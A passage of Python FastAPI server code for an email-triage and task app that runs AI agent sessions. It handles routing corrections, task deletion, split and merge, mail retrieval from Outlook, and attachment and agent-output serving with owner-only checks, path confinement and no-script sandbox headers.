        # owner, 2026-10-27). It used to be two: an evidence line and a ROUTING KIND line, both a record of the press
        m = msgs[0] if msgs else {}
        em, topic = (m.get('FromEmail') or '').lower(), _topic_key(m) if m else ''
        was_said = f'triage had made it {was_kind} work' if was_kind else ''
        learned = f'task{task_id}'
        learning.teach_soon(store, 'not_for_agent', learned,
                               _verdict_facts(m, t, '; '.join(x for x in (was_said, f'the owner says it belongs to {belongs_to.strip()}'
                                                                           if (belongs_to or '').strip() else '') if x)),
                               'subject' if topic else 'sender' if em else 'global', topic or em or None, background=background,
                               stands=lambda: str((store.get_task(task_id) or {}).get('Kind') or '') == 'task')
    # the routing fact (routingmemory) is the mechanical half, task-keyed and weighted; the lesson in words is the line above
    return {'learned': learned,
            **_teach_routing(task_id, 'kind', 'task', belongs_to=belongs_to, background=background,
                             ev=learned, line=False)}


def _reclassify(task_id: int, want: str, background=None) -> None:
    """Move an EXISTING task to a kind the owner just chose, down the task page's own road.

    Four controls reclassify a task and each used to do it its own way: the kind selector (the
    PATCH), the button, a timeline card's operation, and the assistant's "put it on my list" /
    "talk this one through". The last three wrote `Kind` straight to the column - so they taught
    neither memory, and left any live session attached to a task that had changed worker mode.
    One road, so a judgement is worth the same wherever it is given.
    """
    t = store.get_task(task_id) or {}
    if not t or t.get('Kind') == want or t.get('Status') in ('done', 'dropped'): return
    update_task(task_id, TaskBody(Kind=want), background)


def _teach_routing(task_id: int, field: str, value: str, belongs_to: str = None,
                   background=None, ev: str = None, line: bool = True) -> dict:
    """One correction to a triage verdict, learned wherever it came from.

    Every door that overturns a routing field lands here - the task page's button, the kind
    control, the assistant's "put it on my list" - because the SAME judgement taught different
    things depending on which one you used, and the one most people reach for (the kind control)
    taught nothing at all.

    It writes to BOTH memories, which answer different questions. The routing fact
    (routingmemory) is the precise one: this sender, this field, this value, weighted by how many
    times it has held - what the next verdict is shown. The LEARNED.md line is the general one,
    distilled by the hot pass into a pattern about how the owner works. Only the first existed
    for anything but `kind`, so a rerouted repository taught it nothing whatever.

    A failure to learn never fails the correction: the owner's change to their own task lands
    whatever either memory does.
    """
    from . import routingmemory as rmem
    out = {}
    for f, v in (('system', (belongs_to or '').strip()), (field, value)):
        if not v: continue
        try:
            said = rmem.lesson(store, task_id, f, v, belongs_to if f != 'system' else None, ev)
            n = rmem.learn_correction(store, task_id, f, v, ACTOR, reason=said[:200])
            if n: out[f'learned_{f}'] = n
            # ...and what it says about the owner, in words, where every reader reads it - once per correction and only when it taught
            # something new: a re-press of the same button must not spend an AI call restating a known pattern (learning.teach,
            # 2026-10-27 - it was the hot pass's Watching guess and a "ROUTING KIND:" line that only recorded the press)
            if n and line: _teach_line(task_id, f, said, background)
        except Exception as e:
            logger.warning(f'routing memory: {f}={v} on task {task_id} not learned - {e}')
    return out

def _teach_line(task_id: int, field: str, said: str, background=None):
    """One correction of how a task was routed or judged, taught in words (learning.teach) about the topic (else the sender) of the
    mail it came from - the line, or nothing when it says nothing general about the owner. Never raises."""
    try:
        m = next(iter(store.list_messages(task_id)), None) or {}
        # ...a priority or a watch on work the owner wrote down himself overturns no reading of anyone's mail
        if field in ('priority', 'watch') and not m: return
        em, topic = (m.get('FromEmail') or '').lower(), _topic_key(m) if m else ''
        kind = 'judged' if field in ('difficulty', 'data_class') else field if field in ('priority', 'watch') else 'routing'
        learning.teach_soon(store, kind, f'task{task_id}', _verdict_facts(m, store.get_task(task_id), said),
                               'subject' if topic else 'sender' if em else 'global', topic or em or None,
                               section='care' if field in ('kind', 'system', 'priority', 'watch') else 'work', background=background)
    except Exception as e:
        logger.debug(f'routing lesson not taught: {e}')

@app.post('/api/tasks/{task_id}/not-a-task')
def not_a_task(task_id: int, body: NotATaskBody = None, background: BackgroundTasks = None):
    """Owner verdict: never needed to be a task. Writes the verdict to memory (_teach_not_a_task
    - a note, never a policy: muting a sender is "Skip this sender", not a side effect of this),
    then deletes the task - its messages stay in the feed as 'filed'.

    learn=false is the lighter verdict: THIS one is just chatter (someone answered "yes"), with
    nothing to conclude - delete the task and teach nothing."""
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    from . import recentlydeleted
    snap = recentlydeleted.task_snapshot(store, task_id)          # ...kept for the Undo line, verdict marks and all
    msgs, learned = store.list_messages(task_id), None
    was_kind, was_route = operations.verdict_of_task(store, task_id)
    operations.record_direct(store, 'task.not_a_task', task_id, {}, ACTOR, {'deleted': True}, verdict=was_kind, route_id=was_route)
    if msgs and (body is None or body.learn):
        src = _teach_not_a_task(msgs[0], background)
        if src: learned = {'source': src}
    # whatever was (or was not) learned about the sender, THIS conversation has been ruled on:
    # the owner's ignore route is what ingest.veto reads before the next message on it can open
    # a task (store.owner_verdict_on_thread) - the six-tasks-from-one-chat failure
    if msgs:
        snap['ignore'] = store.add_route(msgs[0]['MessageId'], None, 'ignore', None,
                                         f"not a task - {(msgs[0].get('Subject') or 'this conversation')[:80]}", [], ACTOR)
    if learned: snap['taught'] = learned['source']        # ...the Undo takes back the line it teaches (learning.untaught)
    kept = recentlydeleted.keep_task(store, snap)
    store.audit('task', task_id, 'not_a_task_delete', ACTOR)
    _drop_task(task_id)
    return {'ok': True, 'learned': learned, **kept}

class SplitHalf(BaseModel): title: str | None = None; summary: str | None = None; items: list[str] | None = None   # the to-dos that go with it
class TaskSplitBody(BaseModel):
    second: SplitHalf
    first: SplitHalf | None = None
    move_message_ids: list[int] = []
class MergeBody(BaseModel): into: int

@app.get('/api/tasks/{task_id}/split/suggest')
def split_suggest(task_id: int):
    """What are the two jobs in here? A proposal only - nothing is created until the owner
    confirms, and with no AI brain connected the second job is left empty for the owner to name."""
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    return reshape.propose_split(store, task_id, _llm())

@app.post('/api/tasks/{task_id}/split')
def split_task_api(task_id: int, body: TaskSplitBody):
    """Triage filed two jobs as one. This task keeps its ref, session and report; the second
    job becomes a new task, with the messages you ticked."""
    try:
        new = reshape.split_task(store, task_id, body.second.model_dump(),
                                 body.first.model_dump() if body.first else None, body.move_message_ids, ACTOR)
    except ValueError as e:
        raise HTTPException(404 if 'no task' in str(e) else 422, str(e))
    return {'taskId': new, 'ref': task_ref(new)}

@app.post('/api/tasks/{task_id}/split/undo')
def split_undo(task_id: int, body: SkillUndoBody):
    "Undo on the line a part its agent moved out left in the task's chat (reshape.undo_split): what moved comes back - once; the line says it."
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    return reshape.undo_split(store, task_id, body.key)

@app.get('/api/tasks/{task_id}/merge-candidates')
def merge_candidates_api(task_id: int, q: str = ''):
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    return {'data': reshape.merge_candidates(store, task_id, q=q[:200])}

@app.post('/api/tasks/{task_id}/merge')
def merge_task_api(task_id: int, body: MergeBody):
    """Fold this task into `into` - the same job, filed twice. This one is dropped with a
    pointer at the survivor; a task with a live session cannot be folded away underneath it."""
    if hub_term.for_task(task_id):     # for_task only ever returns a LIVE session
        raise HTTPException(422, f'{task_ref(task_id)} has a session running - close or pause it first')
    try:
        return reshape.merge_tasks(store, task_id, body.into, ACTOR)
    except ValueError as e:
        raise HTTPException(404 if 'no task' in str(e) else 422, str(e))

@app.post('/api/tasks/purge-dropped')
def purge_dropped():
    victims = [t['TaskId'] for t in store.list_tasks('dropped')]
    for tid in victims:
        store.audit('task', tid, 'purge_dropped', ACTOR)
        _drop_task(tid)
    return {'ok': True, 'deleted': len(victims)}

def work_on_task(tid: int) -> str:
    """What deleting this task would DESTROY, in words - '' when there is nothing to lose. An agent
    on it, a report it wrote, a commit it made: none of that can be recovered, and one sentence in
    the chat used to be enough to lose all three (the 2026-09-03 break test: "not ours" about the
    Teams outage deleted TQ-0002, its agent report and its drafted reply)."""
    if not store.get_task(tid): return ''
    had = []
    try:
        # live_sessions is the same truth the pipe reads for "an agent has this one" - for_task alone
        # misses a session the watcher knows about
        live = hub_term.for_task(tid) or next((x for x in hub_term.live_sessions() if x.get('taskId') == tid), None)
        if live: had.append('an agent is working it')
    except Exception: pass
    # A written reply waiting for a yes is work too, and nothing else records it: the drafter leaves no
    # comment, so a reply-only task answered "not ours" was hard-deleted with the draft inside it
    # (2026-09-10 audit). An EMPTY pending review is only a question nobody answered - still deletable.
    rv = store.pending_review(tid)
    if rv and str(rv.get('DraftText') or '').strip(): had.append('it carries a reply waiting to be sent')
    cs = store.list_comments(tid)
    if any(str(c.get('Body') or '').startswith((*REPORTS, 'HANDOVER NOTE')) for c in cs): had.append('it carries an agent report')
    # the router's own bookkeeping ('not auto-started', 'start failed', 'queued') is not an agent's work: a task
    # nothing ever ran on stays deletable however loudly the pipeline explained why (PW-073)
    if any(str(c.get('ActorType') or '') == 'agent' and str(c.get('Actor') or '') != 'router' for c in cs) and 'it carries an agent report' not in had:
        had.append('an agent has worked on it')
    return ' and '.join(had)


def _file_task(tid: int, why: str) -> str:
    """The task behind a filed message: DELETED when nothing was ever done on it, ARCHIVED (closed,
    with the reason on it) when an agent touched it. Returns 'deleted' or 'archived'."""
    lost = work_on_task(tid)
    if not lost:
        _drop_task(tid); return 'deleted'
    from . import concierge
    concierge.close_task(store, tid, ACTOR, save=False)         # the work is kept; Mark done stops the agent
    store.add_comment(tid, ACTOR, 'human', f'Archived, not deleted - {why}. Kept because {lost}.')
    store.audit('task', tid, 'archived_not_deleted', ACTOR, detail={'why': why, 'kept': lost})
    return 'archived'


def _drop_task(tid: int):
    """Deleting a task must also stop the agent working it. "Not a task" read as a kill - it
    was not: the pty kept running, kept editing files, and kept holding the task id, so when
    SQLite handed that id to the NEXT task the orphan showed up as the agent working it. A
    task that no longer exists has nobody working it, by definition. Its process is let go of behind the answer (terminal.close `behind`);
    what it writes for the task as it ends is deleted with it once it has, unless the id is another task's by then."""
    def after():
        if not store.get_task(tid): store.delete_task(tid)
    try:
        live = hub_term.for_task(tid)
        if live:
            hub_term.close(live['sid'], behind=True, then=after)
            logger.info(f'closing the session on task {tid} - the task was deleted')
    except Exception as e:
        logger.warning(f'could not close the session on deleted task {tid}: {e}')
    store.delete_task(tid)

def _source_app(m: dict) -> str:
    "The name of the app a message's own link opens - its connection's (funnel.CONN_LABELS) - '' with no link or no connection known."
    if not m.get('SourceLink'): return ''
    from .outbound import _source_connector_id
    from .funnel import CONN_LABELS
    try:
        cid = _source_connector_id(store, m.get('Channel'), m.get('SourceName'))
        return CONN_LABELS.get(str((store.get_connector(cid) or {}).get('Type') or '') if cid else '', '')
    except Exception: return ''          # a name is a nicety: the message reads the same without it


def _readable(m: dict, verdict=False) -> dict:
    """A message with its ReadText beside the body as stored (triage.read_text) - what every screen shows, less the wrapper its
    triage named (a banner, a stamp, a legal footer: the verdict's `wrapper`). `verdict`: its verdict when already read (task_verdicts)."""
    from .triage import read_text, wrapper_of
    from .channels import kept_links
    try:
        v = store.message_verdict(m['MessageId']) if m and verdict is False else verdict
        # ...and its own links behind words, for the screens to draw as links (mailLinks.js opens them in the system browser)
        # ...and the app its link opens, by the connection it came in through: "Open in Outlook", never a bare "open the original"
        return m | {'ReadText': read_text(m.get('BodyText') or '', m.get('OwnText'), wrapper_of(v)), 'Links': kept_links(m),
                    'SourceApp': _source_app(m)} if m else m
    except Exception: return m


@app.get('/api/messages/{mid}')
def get_message(mid: int, fyi: bool = False):
    """One message, whole body - the timeline row only carries a 4000-char preview."""
    m = store.get_message(mid)
    if not m: raise HTTPException(404, 'message not found')
    # ...and triage's reading of it, for an item no task holds - an FYI, a report: "What this says", "What matters to you" (ItemSections)
    # ...and the earlier mails quoted under it, each its own (triage.chain): a forward carries the only copy of what it forwards
    doc = _mail_document(m)
    if fyi and m.get('Channel') == 'email':
        doc['Thread'] = _mail_thread_headers(m)
        # ONE EMAIL IS LISTED ONCE (the owner, 2026-12-31: the same two mails stood under "Earlier in this email" and again under "Also in this
        # conversation"): what is quoted under it and is here as its own mail is that mail; a quote nobody holds stays
        doc['Chain'] = _quoted_only(doc['Chain'], doc['Thread'])
    return doc


def _quoted_only(chain: list, thread: list) -> list:
    "The quoted mails that are not in `thread` as mails of their own: the same words by the same sender are the same mail."
    from .triage import split_own
    flat = lambda s: re.sub(r'\W+|mailto|cid', '', str(s or '').lower())
    held = [(str(r.get('FromEmail') or '').lower(), flat(b.get('OwnText') or split_own(b.get('BodyText') or '', floor=0)[0]))
            for r in thread if (b := store.get_message(r['MessageId']))]
    def here(c):
        words, who = flat(c['text'])[:120], str(c.get('email') or '').lower()
        return len(words) >= 12 and any((not who or not e or e == who) and t.startswith(words[:len(t)] if len(t) >= 12 else words) for e, t in held)
    return [c for c in chain if not here(c)]


def _mail_document(m):
    from .triage import chain
    doc = (_readable(m) or {}) | {'reading': store.message_thread(m['MessageId']),
                                 'Chain': chain(m.get('BodyText') or '', m.get('OwnText'))}
    if str(m.get('ExternalId') or '').startswith('graph:'):
        try: meta = json.loads(m.get('MailMetaJson') or '{}')
        except (ValueError, TypeError): meta = {}
        # Legacy rows predate the preview flag. Graph caps previews at 255 and our sync at 20k.
        n = len(m.get('BodyText') or '')
        doc['MayHaveMore'] = n == 20000 or (isinstance(meta, dict) and meta.get('preview_only', n == 255))
    return doc


def _mail_thread_headers(m):
    # Never join unrelated notices by subject. Keep bodies lazy and scope to the original mailbox.
    if not m.get('ConversationId') or not m.get('SourceName'): return []
    from .triage import split_own
    # ...`Preview`: its first words, so two mails of one subject are told apart before either is opened
    first = lambda r: ' '.join((r.pop('OwnText') or split_own(r.pop('Top') or '', floor=0)[0]).split())[:160]
    rows = store._rows("""SELECT MessageId, FromName, FromEmail, Direction, Subject, SentAt, OwnText, substr(BodyText, 1, 1200) AS Top FROM message
                          WHERE Channel='email' AND SourceName=? AND ConversationId=? AND MessageId<>?
                          ORDER BY SentAt DESC, MessageId DESC""",
                       (m['SourceName'], m['ConversationId'], m['MessageId']))
    return [{**{k: v for k, v in r.items() if k not in ('OwnText', 'Top')}, 'Preview': first(dict(r))} for r in rows]


@app.get('/api/messages/{mid}/full-email')
def full_email(mid: int, request: Request):
    """One explicit owner read. Never overwrite the triaged copy or route it again."""
    _owner_only(request, 'Only the owner can retrieve the original email.')
    from urllib.parse import quote
    from . import chains, channels, outbound
    m = store.get_message(mid)
    if not m: raise HTTPException(404, 'Message not found.')
    mailbox = m.get('SourceName')
    ext = str(m.get('ExternalId') or '')
    if m.get('Channel') != 'email' or not mailbox or not ext.startswith('graph:') or ext[6:] in ('', '.', '..'):
        raise HTTPException(422, 'This message has no Outlook original.')
    cid = outbound._source_connector_id(store, 'email', mailbox)
    if not cid: raise HTTPException(422, 'Reconnect the original mailbox to read this email.')
    try:
        token = outbound._graph_token(store, connector_id=cid)
        [msg] = chains.fetch_graph(token, quote(mailbox, safe='@'), [quote(ext[6:], safe='')])
        if msg.get('id') != ext[6:] or (m.get('ConversationId') and msg.get('conversationId') != m['ConversationId']):
            raise ValueError('Different message')
        body = msg.get('body') or {}
        text = body.get('content') if body.get('contentType') == 'text' else channels._clean(body.get('content'))
        if not text: raise ValueError('No body')
    except Exception:
        raise HTTPException(502, 'Could not retrieve the full email from Outlook.') from None
    doc = _mail_document({**m, 'BodyText': text, 'OwnText': channels._own(msg) or None})
    return {**doc, 'MayHaveMore': False, 'Links': channels.mail_links(body.get('content'))}

# SVG/HTML as a navigable document on this origin runs script as Taskuary. PNG/JPEG
# stay `inline` so the panel <img> can draw them; SVG still displays in <img> with
# Content-Disposition: attachment (the tab-open case is what this blocks).
_NOSCRIPT = ('image/svg+xml', 'image/svg', 'text/html', 'application/xhtml+xml',
             'text/xml', 'application/xml', 'text/javascript', 'application/javascript')

def _att_filename(name: str) -> str:
    """Content-Disposition cannot carry CR/LF or a path - take the first line, then
    the basename. Mail names are mostly cleaned on save; this is the last gate."""
    n = Path((str(name or 'attachment').splitlines() or ['attachment'])[0]).name[:120]
    return n or 'attachment'

def _disposition(kind: str, name: str) -> str:
    """inline/attachment with the file's name, the way FileResponse writes it: a plain name as is, anything else (a space, an
    en dash, a quote, '%') as RFC 5987 filename*. A hand-written filename="..." raised UnicodeEncodeError on a published page
    titled with an en dash - a 500 on both Open and Download - and a '"' in a name cut the header short."""
    from urllib.parse import quote
    n = _att_filename(name); q = quote(n)
    return f'{kind}; filename="{n}"' if q == n else f"{kind}; filename*=utf-8''{q}"

GONE = 'was moved or deleted'      # the words every file route says a missing file with, so the page can say it the same way
# ...and every file they serve is asked for afresh (Cache-Control: no-cache - its ETag makes the asking cheap): an agent overwrites its
# one final file in place, and a cached copy previewed the version before; a file deleted since was still "there" to the browser

@app.get('/api/messages/{mid}/thread')
def message_thread(mid: int, limit: int = 40):
    """Everything said on this conversation, oldest last - INCLUDING the owner's own replies.

    A chat row that never became a task showed only itself in the panel, so a reply sent from
    Teams or Outlook was invisible here - even though it is ingested (channels.py stores the
    owner's own lines as `context` rows) and the assistant reads it perfectly well when it writes
    the brief. The history on screen disagreed with the history the assistant reasons from, and
    the screen was the one that was wrong.

    `context` rows are deliberately kept OUT of the feed - they are not things that happened TO
    the owner - but they are exactly what makes a thread read as a conversation, so they belong
    here."""
    m = store.get_message(mid)
    if not m: raise HTTPException(404, 'message not found')
    msgs = store.thread_messages(m.get('ConversationId'), m.get('Subject'), limit)
    # ...and what was DECIDED about it. A row with no task has no task detail to read a
    # history out of, and "not ours" is precisely the verdict that leaves it without one.
    return {'messages': [_readable(x) for x in (msgs or [m])], 'conversationId': m.get('ConversationId') or '',
            'routes': store.message_routes(mid), 'reviews': store.reviews_for_message(mid)}

@app.get('/api/messages/{mid}/attachments')
def message_attachments(mid: int):
    if not (m := store.get_message(mid)): raise HTTPException(404, 'message not found')
    return {'data': mailfiles.of_message(store, m)}




# GET and HEAD: the page asks HEAD before it saves (Attachments.saveFile), so a file that is gone is a line on the page, never the
# window navigated to a JSON 404 - the desktop window has no Back to come home with
@app.api_route('/api/attachments/{aid}', methods=['GET', 'HEAD'])
def attachment(aid: int, download: bool = False, preview: bool = False, sheet: str = '', to: str = ''):
    """The bytes, or a preview - on the road a file an agent made is served (_serve_file). Path is confined to the attachments dir;
    SVG/HTML never render as a document on this origin."""
    a = store.get_attachment(aid)
    if not a: raise HTTPException(404, 'attachment not found')
    path = _attachment_path(a.get('Path'))
    if not path and a.get('Path'):
        raise HTTPException(404, f'{_att_filename(a.get("Name"))} {GONE} from Taskuary\'s attachments folder - open the original message for it')
    if not path:
        raise HTTPException(404, 'this one was never saved - open the original message for it')
    return _serve_file(path, a.get('Name'), _att_type(a), download, preview, sheet, f'attachment {aid}', to)


def _signed_for_owner(request: Request, path: Path, name: str, download: bool):
    """A form sign_form filled, as the OWNER is shown it: signed, the very bytes his press sends (handsign.signed) - None for any other file,
    or any caller but him: a session reads the copy it made, unsigned, so his handwriting never reaches one (red team round 7)."""
    from . import handsign
    if path.suffix.lower() != '.pdf' or guard.scope_of(cfg['server'], request.headers) in (guard.AGENT, guard.STRANGER): return None
    try: got = handsign.signed(path.read_bytes())
    except RuntimeError as e: raise HTTPException(409, str(e))
    if got is None: return None
    r = Response(got, media_type='application/pdf'); r.headers['Content-Disposition'] = _disposition('attachment' if download else 'inline', name)
    return _sealed(r, 'application/pdf')

@app.api_route('/api/task-artifacts/{aid}', methods=['GET', 'HEAD'])
def task_artifact(aid: int, request: Request, download: bool = False, to: str = ''):
    """Open or download a session artifact without exposing arbitrary local files."""
    from . import session_artifacts
    artifact = store.get_task_artifact(aid)
    if not artifact: raise HTTPException(404, 'artifact not found')
    path = session_artifacts.confined(artifact.get('Path'))
    if not path: raise HTTPException(404, f'{_att_filename(artifact.get("Name"))} {GONE} - it is no longer in Taskuary\'s artifacts folder')
    if not to and (got := _signed_for_owner(request, path, _att_filename(artifact.get('Name')), download)): return got
    # a picture the chat SHOWED (session_artifacts.shown) is drawn by <img> as itself, and a PDF by the browser's viewer (application/pdf
    # inline, as the outputs route serves one); anything that could run - SVG, a page - comes back as text like a Claude page below, for
    # the sandboxed frame or the reader to draw (_NOSCRIPT)
    name = _att_filename(artifact.get('Name'))
    kind = served_type(artifact.get('ContentType'), name if Path(name).suffix else path.name)
    if not to and artifact.get('Kind') == 'shown' and (kind.startswith('image/') or kind == 'application/pdf') and kind not in _NOSCRIPT:
        response = Response(path.read_bytes(), media_type=kind)
        response.headers['Content-Disposition'] = _disposition('attachment' if download else 'inline', name)
        return _sealed(response, kind)
    # SAVED, a page the agent published or showed is the file itself - its own type and its own extension: a published page is
    # titled ("Budget coverage"), and the download was a text file with no extension that opened in nothing. An attachment is
    # never drawn on this origin, so its script cannot run as Taskuary.
    if download and not to and artifact.get('Kind') in ('claude_artifact', 'shown'):
        if not Path(name).suffix and path.suffix: name = f'{name}{path.suffix}'
        return _sealed(FileResponse(path, media_type=kind, filename=name, content_disposition_type='attachment'), kind)
    text = path.read_text(encoding='utf-8', errors='replace')
    # a page a Claude session published: the task page draws it in a sandboxed frame from this TEXT -
    # served as plain text, so opening the url itself never runs the page as Taskuary (_NOSCRIPT)
    if artifact.get('Kind') in ('claude_artifact', 'shown'): media = 'text/plain; charset=utf-8'
    else:
        # Old artifacts copied the raw PTY stream after the useful result. Keep that durable source
        # file intact, but do not make the in-app reader render terminal repaints and tool chatter.
        text, media = text.split('\n## Full session transcript', 1)[0].rstrip() + '\n', 'text/markdown; charset=utf-8'
    if to: return _exported(name if Path(name).suffix else f'{name}{".md" if "markdown" in media else path.suffix}', text.encode('utf-8'), to)
    response = Response(text, media_type=media)
    response.headers['Content-Disposition'] = _disposition('attachment' if download else 'inline', name)
    return _sealed(response, media)

@app.get('/api/task-outputs/{tid}')
def task_outputs(tid: int):
    "The files an agent made for this task in its outputs folder (outputs.py), as the page lists them."
    from . import outputs
    if not store.get_task(tid): raise HTTPException(404, 'task not found')
    return {'data': outputs.listing(tid), 'folder': f'scratch/outputs/{task_ref(tid)}'}


@app.post('/api/task-outputs/{tid}/open')
def open_task_outputs(tid: int, request: Request):
    """The task's outputs folder, opened on THIS computer (Explorer, Finder, the file manager) at the owner's press - the folder the server
    knows for the task (outputs.folder), never a path the page names. Owner only: an agent session has no business opening windows."""
    import webbrowser
    from . import outputs
    _owner_only(request, "opening a folder on this computer is the owner's")
    if not store.get_task(tid): raise HTTPException(404, 'task not found')
    d = outputs.folder(tid)
    if not d.is_dir(): raise HTTPException(404, 'this task has no files yet')
    # ...by its file address, as Open URL opens a page: the system's own handler (Explorer, Finder, the file manager), no process of ours
    threading.Thread(target=webbrowser.open, args=(d.resolve().as_uri(),), daemon=True).start()
    return {'ok': True}


@app.post('/api/tasks/{tid}/local-path')
async def task_local_path(tid: int, request: Request):
    """Paths an agent named in this task's chat, as they are on THIS computer (localpaths.py): `paths` - each that exists under his home or a
    folder the task worked in, resolved; `open` - that one path shown in Explorer, Finder or the file manager, the file selected. Owner only:
    which files are on his computer, and a window opened on his screen, are his."""
    from . import localpaths
    _owner_only(request, "what is on this computer, and opening it there, is the owner's")
    if not store.get_task(tid): raise HTTPException(404, 'task not found')
    body = await request.json() if (await request.body()) else {}
    allowed = localpaths.roots(store, tid)
    if (want := body.get('open')) is not None:
        p = localpaths.resolve(str(want), allowed)
        if not p: raise HTTPException(404, f'{localpaths.candidate(str(want))} is not on this computer, or not in a folder of yours')
        from . import demo
        if demo.enabled(): return {'ok': True, 'opened': False, 'note': 'the demo opens nothing on this computer', **localpaths.described(p)}
        try: localpaths.reveal(p)
        except OSError as e: raise HTTPException(500, f'{p.name} could not be opened here - {e}')
        return {'ok': True, 'opened': True, **localpaths.described(p)}
    asked = [str(x) for x in (body.get('paths') or [])[:40]]
    return {'found': {raw: localpaths.described(p) for raw in asked if (p := localpaths.resolve(raw, allowed))}}


@app.post('/api/tasks/{tid}/replay')
async def make_replay(tid: int, request: Request):
    """The film the page drew of this task's work, made an MP4 (sharing.replay_video): bytes as the body, like a prompt's picture. Nothing is sent."""
    from . import sharing
    _owner_only(request, "a replay is the owner's to make")
    if not store.get_task(tid): raise HTTPException(404, 'task not found')
    film = bytearray()
    async for chunk in request.stream():
        film += chunk
        if len(film) > sharing.REPLAY_MAX: raise HTTPException(413, 'that replay is too large')
    try: return await run_in_threadpool(sharing.replay_video, store, tid, bytes(film), ACTOR)
    except ValueError as e: raise HTTPException(422, str(e))
    except RuntimeError as e:
        logger.warning(f'replay of task {tid} not made: {e}')
        raise HTTPException(502, 'The video could not be made on this computer. Try again.')


# ...before the task's own files: `replays` is no task's number
@app.api_route('/api/task-outputs/replays/{key}', methods=['GET', 'HEAD'])
def replay_file(key: str, download: bool = False):
    from . import sharing
    if not (p := sharing.replay_file(key)): raise HTTPException(404, 'This video is not kept any more - save it again.')
    return _serve_file(p, sharing.REPLAY_NAME, 'video/mp4', download, False, '', 'replay')


@app.api_route('/api/task-outputs/{tid}/{rel:path}', methods=['GET', 'HEAD'])
def task_output(tid: int, rel: str, request: Request, download: bool = False, preview: bool = False, sheet: str = '', turn: int = 0, to: str = ''):
    """One file from THIS task's outputs folder - a name inside it, never a path out of it (outputs.resolve). `preview` gives a
    workbook's sheet as rows (outputs.sheet) or a document's paragraphs and tables (outputs.document); otherwise the bytes: a
    picture drawn as itself, text and anything that could run as plain text, the rest as a download under its own name (_NOSCRIPT,
    as the attachment and artifact routes do). `turn`: that turn's own copy of the file, as it left it (outputs.keep_turn)."""
    from . import outputs
    if not store.get_task(tid): raise HTTPException(404, 'task not found')
    path = outputs.resolve(tid, rel, outputs.turn_folder(tid, turn) if turn > 0 else None)
    if not path: raise HTTPException(404, f'{Path(str(rel).replace(chr(92), "/")).name or "That file"} {GONE} - it is no longer in '
                                          f'{task_ref(tid)}\'s folder ({outputs.folder(tid)})')
    if not to and (got := _signed_for_owner(request, path, path.name, download)): return got
    return _serve_file(path, path.name, outputs.content_type(path.name), download, preview, sheet, f'task {tid} output', to)


def _exported(name: str, data: bytes, to: str):
    "A file saved as another kind (`to`, a row of the Download menu): written by officefiles.export, or a 422 saying why it cannot be."
    from . import officefiles
    try: got, fname = officefiles.export(name, data, to)
    except Exception as e: raise HTTPException(422, f'{_att_filename(name)} cannot be saved as .{_att_filename(to)} - {e}')
    r = Response(got, media_type=officefiles.EXPORTS[to]); r.headers['Content-Disposition'] = _disposition('attachment', fname)
    return _sealed(r, officefiles.EXPORTS[to])


def _serve_file(path: Path, name: str, ct: str, download: bool, preview: bool, sheet: str, what: str, to: str = ''):
    """A confined file as every file route serves it - a mail's attachment and an agent's file alike (the owner, 2026-11-16: "the same
    code both in the agent and on the email"). `preview`: a workbook's sheet as rows or a document's paragraphs and tables, read once per
    content (outputs.previewed); `to`: saved as another kind (_exported); otherwise the bytes: a picture drawn as itself, text and anything
    that could run as plain text, the rest as a download under its own name (_NOSCRIPT)."""
    from . import outputs
    if to: return _exported(name or path.name, path.read_bytes(), to)
    if preview:
        how = outputs.PREVIEW.get(Path(name or path.name).suffix.lower())
        if how not in ('sheet', 'document'): raise HTTPException(422, 'only a workbook or a document has a preview here - open the file itself')
        if how == 'sheet' and not outputs.can_sheet():
            raise HTTPException(501, 'No preview on this install (it needs openpyxl) - Download opens it in your spreadsheet app.')
        try: return outputs.previewed(path, name, sheet)
        except Exception as e:
            logger.info(f'{what} {_att_filename(name)} not previewed - {e}')
            raise HTTPException(422, f'This {"document" if how == "document" else "workbook"} could not be read for a preview - Download it to open it.')
    ct = served_type(ct, name or path.name); low = ct
    # ...an SVG keeps its type so an <img> draws it (a report's chart), as a download - never a page on this origin
    svg = low in _NOSCRIPT and low.startswith('image/')
    if download or svg or not (low.startswith(('image/', 'text/', 'video/', 'audio/')) or low in ('application/json', 'application/pdf')):
        resp = FileResponse(path, media_type=ct, filename=_att_filename(name), content_disposition_type='attachment')
    else:
        # in place: a picture as itself, a PDF for the viewer, a video or sound for the player (FileResponse answers its Range asks, so it
        # seeks), text (and SVG/HTML, which could run as Taskuary) as plain text
        media = ct if low.startswith(('image/', 'video/', 'audio/')) or low == 'application/pdf' else 'text/plain; charset=utf-8'
        if low in _NOSCRIPT: media = 'text/plain; charset=utf-8'
        resp = FileResponse(path, media_type=media, filename=_att_filename(name), content_disposition_type='inline')
    return _sealed(resp, ct)


def _sealed(resp, ct: str):
    """Every file response's own headers: never sniffed, asked for afresh, and - opened as a page itself - a sandbox with no script and no
    origin of ours (CSP sandbox), so nothing a file holds runs as Taskuary. A PDF is left out: the browser's viewer will not draw one sandboxed."""
    resp.headers['X-Content-Type-Options'], resp.headers['Cache-Control'] = 'nosniff', 'no-cache'
    if not str(ct).lower().startswith('application/pdf'): resp.headers['Content-Security-Policy'] = 'sandbox'
    return resp

@app.post('/api/messages/{mid}/attachments/fetch')
def fetch_attachments(mid: int):
    """Pull a message's attachments now - for mail that arrived before Taskuary kept them, and
    for a retry after a Graph hiccup."""
    m = store.get_message(mid)
    if not m: raise HTTPException(404, 'message not found')
    ext = str(m.get('ExternalId') or '')
    if m.get('Channel') != 'email' or not ext.startswith('graph:'):
        raise HTTPException(422, 'only Outlook mail can be re-fetched')
    # the card that reads this mailbox: with two Outlook accounts the first card's token cannot open the second one's mail
    from .outbound import _source_connector_id
    own = _source_connector_id(store, 'email', m.get('SourceName'))
    c = store.get_connector(own, with_secret=True) if own else store.get_connector_by_type('outlook', with_secret=True)
    if not c or c.get('Type') != 'outlook': raise HTTPException(422, 'no Outlook connection')
    from .channels import fetch_mail_attachments, graph_creds, graph_token
    try:
        gcfg, gsec, _ = graph_creds(store, c)
        n = fetch_mail_attachments(store, mid, graph_token(gcfg, gsec), m.get('SourceName'), ext.split(':', 1)[1])
    except Exception as e:
        raise HTTPException(422, str(e)[:300])
    return {'fetched': n, 'data': [_att_row(a) for a in store.list_attachments(mid)]}

# ── answering the calendar (calwrite.py): his Accept or Decline tells the calendar at the press, once; Propose a new time and Find a time
